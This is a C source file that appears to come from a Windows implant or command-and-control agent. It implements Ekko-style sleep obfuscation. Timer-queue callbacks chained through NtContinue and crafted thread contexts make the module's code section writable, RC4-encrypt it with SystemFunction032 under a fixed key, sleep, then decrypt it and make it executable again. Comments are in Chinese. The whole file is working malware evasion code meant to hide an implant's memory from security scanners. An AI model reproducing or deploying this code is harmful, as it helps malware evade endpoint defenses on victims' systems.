#include "SleepObf.h"
#include "PEBWalk.h"
#include "Memory.h"
#include "Globals.h"

char g_Key[16] = {
    0x55,0x55,0x55,0x55, 0x55,0x55,0x55,0x55,
    0x55,0x55,0x55,0x55, 0x55,0x55,0x55,0x55
};
USTRING key = { 16, 16, (uint8_t*)g_Key };


static uint16_t g_Advapi32[] = {
    'a','d','v','a','p','i','3','2','.','d','l','l', 0
};
UNICODE_STRING us = { 24, 26, g_Advapi32 };

typedef int (__stdcall* pfnSystemFunction032)(
    USTRING* Data,
    USTRING* Key
);
pfnSystemFunction032 pSystemFunction032 = 0;

bool EventSet(void* event) {
    if (!API.NtSetEvent(event, 0)) {
        return true;
    }

    return false;
}

// 设定事件，用于等待保证运行顺序
void* EvtWait = 0;
void* EvtAwake = 0;


void SleepObf(uint32_t time) {
    if (time < 100) {
        return;
    }

    if (!pAdvapi32) {
        API.LdrLoadDll(0, 0, &us, (void**)&pAdvapi32);
    }

    if (!pSystemFunction032) {
        char name[] = "SystemFunction032";
        ANSI_STRING u = { 18, 19, (uint8_t*)name };

        API.LdrGetProcedureAddress(pAdvapi32, &u, 0, (void**)&pSystemFunction032);
    }

    struct CONTEXT OriginCtx = { 0 };
    struct CONTEXT ProtRW = { 0 };
    struct CONTEXT Encode = { 0 };
    struct CONTEXT ToSleep = { 0 };
    struct CONTEXT Decode = { 0 };
    struct CONTEXT ProtRX = { 0 };
    struct CONTEXT Awaking = { 0 };

    // 创建 Timer 队列
    void* hTimerQueue;
    if (API.RtlCreateTimerQueue(&hTimerQueue) >= 0 ) {
        if (API.NtCreateEvent(&EvtWait, 0x1F0003, 0, NotificationEvent, false) >= 0 &&
            API.NtCreateEvent(&EvtAwake, 0x1F0003, 0, NotificationEvent, false) >= 0
        ) {
            void* hTimer[8] = { 0 };
            if (API.RtlCreateTimer(hTimerQueue , &hTimer[0], (WAITORTIMERCALLBACK)API.RtlCaptureContext, (void*)&OriginCtx, 0, 0, 0x00000020) >= 0) {
                
                API.RtlCreateTimer(hTimerQueue, &hTimer[1], (WAITORTIMERCALLBACK)EventSet, EvtWait, 50, 0, 0x000000C);

                API.WaitForSingleObjectEx(EvtWait, 0xFFFFFFFF, false);

                OriginCtx.Rsp -= 8;

                // 开始布置睡眠混淆
                MemCopy(&ProtRW, &OriginCtx, sizeof(struct CONTEXT));
                MemCopy(&Encode, &OriginCtx, sizeof(struct CONTEXT));
                MemCopy(&ToSleep, &OriginCtx, sizeof(struct CONTEXT));
                MemCopy(&Decode, &OriginCtx, sizeof(struct CONTEXT));
                MemCopy(&ProtRX, &OriginCtx, sizeof(struct CONTEXT));
                MemCopy(&Awaking, &OriginCtx, sizeof(struct CONTEXT));

                uint64_t ProtVal = 0;
                ProtRW.Rip = (uint64_t)API.VirtualProtect;
                ProtRW.Rcx = (uint64_t)Text.addr;
                ProtRW.Rdx = Text.size;
                ProtRW.R8 = PAGE_READWRITE;
                ProtRW.R9 = (uint64_t)&ProtVal;

                USTRING t = { Text.size, Text.size, Text.addr };

                Encode.Rip = (uint64_t)pSystemFunction032;
                Encode.Rcx = (uint64_t)&t;
                Encode.Rdx = (uint64_t)&key;

                ToSleep.Rip = (uint64_t)API.WaitForSingleObjectEx;
                ToSleep.Rcx = (uint64_t)-1;
                ToSleep.Rdx = time;
                ToSleep.R8 = false;

                Decode.Rip = (uint64_t)pSystemFunction032;
                Decode.Rcx = (uint64_t)&t;
                Decode.Rdx = (uint64_t)&key;

                ProtRX.Rip = (uint64_t)API.VirtualProtect;
                ProtRX.Rcx = (uint64_t)Text.addr;
                ProtRX.Rdx = Text.size;
                ProtRX.R8 = PAGE_EXECUTE_READ;
                ProtRX.R9 = (uint64_t)&ProtVal;

                Awaking.Rip = (uint64_t)API.NtSetEvent;
                Awaking.Rcx = (uint64_t)EvtAwake;
                Awaking.Rdx = 0;

                // 使用 NtContinue 来触发各种任务
                API.RtlCreateTimer(hTimerQueue, &hTimer[2], (WAITORTIMERCALLBACK)API.NtContinue, &ProtRW, 100, 0, 0x00000020);
                API.RtlCreateTimer(hTimerQueue, &hTimer[3], (WAITORTIMERCALLBACK)API.NtContinue, &Encode, 200, 0, 0x00000020);
                API.RtlCreateTimer(hTimerQueue, &hTimer[4], (WAITORTIMERCALLBACK)API.NtContinue, &ToSleep, 300, 0, 0x00000020);
                API.RtlCreateTimer(hTimerQueue, &hTimer[5], (WAITORTIMERCALLBACK)API.NtContinue, &Decode, 400, 0, 0x00000020);
                API.RtlCreateTimer(hTimerQueue, &hTimer[6], (WAITORTIMERCALLBACK)API.NtContinue, &ProtRX, 500, 0, 0x00000020);
                API.RtlCreateTimer(hTimerQueue, &hTimer[7], (WAITORTIMERCALLBACK)API.NtContinue, &Awaking, 600, 0, 0x00000020);

                // 等待任务完成
                API.WaitForSingleObjectEx(EvtAwake, 0xFFFFFFFF, false);
            }
            if (EvtWait) {
                API.NtClose(EvtWait);
                EvtWait = 0;
            }
            if (EvtAwake) {
                API.NtClose(EvtAwake);
                EvtAwake = 0;
            }
        }
        if (hTimerQueue) {
            API.RtlDeleteTimerQueueEx(hTimerQueue, (void*)(uint64_t)-1);
            hTimerQueue = 0;
        }
    }
}